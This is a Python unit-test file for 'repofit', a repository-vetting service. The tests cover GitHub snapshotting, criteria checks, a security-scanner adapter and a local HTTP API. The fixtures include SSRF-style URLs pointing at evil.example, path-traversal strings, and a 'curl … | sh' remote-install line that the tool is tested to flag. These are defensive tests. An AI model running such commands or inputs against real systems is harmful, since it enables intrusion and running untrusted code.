import base64
import hashlib
import json
import tempfile
import threading
import unittest
from datetime import datetime, timezone
from http.server import HTTPServer
from pathlib import Path
from unittest.mock import patch
from urllib.request import urlopen

from repofit.core import (
    CRITERIA, RepoError, assess, cisco_driver, evaluate, parse_criteria,
    parse_repo, safe_path, snapshot, static_signals,
)
from repofit.__main__ import Service, make_handler

NOW = datetime(2026,12,23,tzinfo=timezone.utc)
COMMIT = "a"*40
TREE = "b"*40
def digest(b):
    return hashlib.sha1(f"blob {len(b)}\0".encode()+b).hexdigest()

class FakeGitHub:
    remaining="20"
    def __init__(self, files=None, private=False, truncated=False, archived=False):
        self.files=files or {"README.md":"Runs locally. No API keys are required. Fully offline. Supports Apple Silicon.",
                             "LICENSE":"MIT license"}
        self.private=private
        self.truncated=truncated
        self.archived=archived
        self.calls=[]
        self.data={}
        self.entries=[]
        for path, text in self.files.items():
            raw=text.encode()
            sha=digest(raw)
            self.data[sha]=raw
            self.entries.append({"path":path,"type":"blob","mode":"100644","sha":sha,"size":len(raw)})
    def get(self, route):
        self.calls.append(route)
        if route=="/repos/test/fixture":
            return {"private":self.private,"default_branch":"main","license":{"spdx_id":"MIT"},
                    "archived":self.archived,"pushed_at":"2026-12-01T10:00:00Z"}
        if route.endswith("/commits/main"):
            return {"sha":COMMIT,"commit":{"tree":{"sha":TREE}}}
        if route.endswith("?recursive=1"):
            return {"tree":self.entries,"truncated":self.truncated}
        raw=self.data[route.rsplit("/",1)[1]]
        return {"encoding":"base64","content":base64.b64encode(raw).decode()}

class RepoTests(unittest.TestCase):
    def snap(self, **kw):
        return snapshot("test/fixture",FakeGitHub(**kw))
    def test_parse_repo(self):
        self.assertEqual(parse_repo("https://github.com/Test/repo.git"),"Test/repo")
    def test_reject_ssrf(self):
        for v in ("https://evil.example/x/y","https://github.com@evil.example/a/b",
                  "https://github.com/a/b?x=1","../../etc","test/fixture/tree/main","a/%2e%2e"):
            with self.subTest(v=v), self.assertRaises(RepoError):
                parse_repo(v)
    def test_criteria_mandatory(self):
        self.assertEqual(parse_criteria("open_source"),("open_source","security_screening"))
    def test_unknown_criterion(self):
        with self.assertRaises(RepoError): parse_criteria("not-real")
    def test_complete_pinned_snapshot(self):
        s=self.snap()
        self.assertEqual(s["commit"],COMMIT)
        self.assertTrue(s["coverage"]["complete"])
        self.assertEqual(s["coverage"]["inspected_text_files"],2)
    def test_private_refused(self):
        with self.assertRaises(RepoError): self.snap(private=True)
    def test_truncated_is_unknown_not_pass(self):
        report=assess(self.snap(truncated=True),now=NOW)
        self.assertEqual(report["requirements"]["security_screening"]["status"],"UNKNOWN")
    def test_binary_or_unknown_format_coverage(self):
        s=self.snap(files={"README.md":"hello","foo.zip":"binary placeholder"})
        self.assertFalse(s["coverage"]["complete"])
    def test_blob_integrity(self):
        api=FakeGitHub()
        fake=api.entries[0]["sha"]
        api.data[fake]=b"tamper"
        s=snapshot("test/fixture",api)
        self.assertFalse(s["coverage"]["complete"])
    def test_path_rejections(self):
        for p in (".","../evil","x/../../evil","/abs",".git/config",".GIT/config","foo\\bar","x:y"):
            with self.subTest(p=p): self.assertFalse(safe_path(p))
    def test_path_collision(self):
        s=self.snap(files={"README.md":"a","readme.md":"b"})
        self.assertFalse(s["coverage"]["complete"])
    def test_documentary_positive_not_runtime(self):
        r=assess(self.snap(),now=NOW)
        for k in ("open_source","active_maintenance","local_execution","macos_arm64",
                  "no_mandatory_api_keys","no_mandatory_cloud","security_screening"):
            self.assertEqual(r["requirements"][k]["status"],"PASS",k)
        self.assertEqual(r["requirements"]["local_execution"]["level"],"documented_only")
        self.assertEqual(r["requirements"]["zero_additional_cost"]["status"],"UNKNOWN")
        self.assertFalse(r["execution_authorized"])
        self.assertEqual(r["decision"],"NEEDS_EVIDENCE")
    def test_archived_blocked(self):
        r=assess(self.snap(archived=True),now=NOW)
        self.assertEqual(r["decision"],"BLOCKED")
    def test_cost_not_inferred(self):
        r=assess(self.snap(files={"README.md":"Requires a paid subscription."}),now=NOW)
        self.assertEqual(r["requirements"]["zero_additional_cost"]["status"],"FAIL")
    def test_shell_signal_is_review_not_malware_verdict(self):
        s=self.snap(files={"README.md":"curl https://example.invalid/install | sh"})
        self.assertEqual(static_signals(s)[0]["rule"],"REMOTE_PIPE_SHELL")
        self.assertEqual(assess(s,now=NOW)["requirements"]["security_screening"]["status"],"UNKNOWN")
    def test_cisco_missing_blocks_eligibility(self):
        s=self.snap(files={"skills/demo/SKILL.md":"---\nname: demo\n---\nExample"})
        r=assess(s,["open_source"],now=NOW)
        self.assertEqual(r["requirements"]["security_screening"]["driver"]["state"],"UNKNOWN")
        self.assertEqual(r["decision"],"NEEDS_EVIDENCE")
    def test_cisco_adapter_high_and_clear(self):
        s=self.snap(files={"SKILL.md":"---\nname: demo\n---\nExample"})
        with tempfile.TemporaryDirectory() as td:
            exe=Path(td)/"trusted-test-fixture"
            exe.write_text("test fixture, never executed")
            exe.chmod(0o700)
            class Done: returncode=0
            for severity, expected in (("CRITICAL","BLOCK"),("SAFE","CLEAR"),("MEDIUM","REVIEW")):
                def fake_run(args, **kw):
                    self.assertEqual(args[1],"scan")
                    self.assertNotIn("--use-llm",args)
                    self.assertNotIn("GITHUB_TOKEN",kw["env"])
                    self.assertTrue((Path(args[2])/"SKILL.md").exists())
                    kw["stdout"].write(json.dumps({"max_severity":severity,
                         "findings":[] if severity=="SAFE" else [{"severity":severity}]}).encode())
                    return Done()
                d=cisco_driver(s,str(exe),runner=fake_run)
                self.assertEqual(d["state"],expected)
                self.assertFalse(any(Path(td).glob("snapshot*")))
    def test_cisco_invalid_format_unknown(self):
        s=self.snap(files={"SKILL.md":"Example"})
        with tempfile.TemporaryDirectory() as td:
            exe=Path(td)/"fixture"
            exe.touch(); exe.chmod(0o700)
            class Done: returncode=0
            def invalid(args,**kw):
                kw["stdout"].write(b'{}')
                return Done()
            self.assertEqual(cisco_driver(s,str(exe),runner=invalid)["state"],"UNKNOWN")
    def test_select_subset_always_security(self):
        r=evaluate("test/fixture",["open_source"],api=FakeGitHub())
        self.assertEqual(set(r["requirements"]),{"open_source","security_screening"})
    def test_api_routes_cache_budget(self):
        calls=[]
        def fixture(*args,**kw):
            calls.append(args)
            return {"repository":args[0],"decision":"NEEDS_EVIDENCE"}
        service=Service(evaluator=fixture)
        server=HTTPServer(("127.0.0.1",0),make_handler(service))
        thread=threading.Thread(target=server.serve_forever,daemon=True)
        thread.start()
        address=f"http://127.0.0.1:{server.server_port}"
        try:
            def get(path):
                with urlopen(address+path,timeout=2) as res: return json.load(res)
            self.assertEqual(get("/health")["status"],"ok")
            self.assertIn("security_screening",get("/v1/criteria")["mandatory"])
            self.assertEqual(get("/openapi.json")["openapi"],"3.1.0")
            for _ in range(2):
                self.assertEqual(get("/v1/evaluate?repo=test/fixture")["repository"],"test/fixture")
            self.assertEqual(len(calls),1)
            service.get("test/other",CRITERIA)
            with self.assertRaises(RepoError) as err: service.get("test/third",CRITERIA)
            self.assertEqual(err.exception.status,429)
        finally:
            server.shutdown();thread.join();server.server_close()
if __name__=="__main__":
    unittest.main()
